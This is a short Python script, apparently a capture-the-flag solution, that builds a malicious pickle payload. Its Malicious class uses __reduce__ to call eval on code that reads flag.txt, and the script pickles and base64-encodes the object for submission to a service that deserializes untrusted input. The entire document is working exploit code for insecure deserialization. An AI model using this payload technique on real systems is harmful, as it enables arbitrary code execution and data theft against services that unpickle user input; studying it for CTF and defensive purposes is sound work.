import pickle
import base64
from typing import Any;
class Malicious:
    def __reduce__(self):
        return (eval,("open('flag.txt').read()",))
payload = pickle.dumps(Malicious())
encoded = base64.b64encode(payload).decode()
print(encoded)
        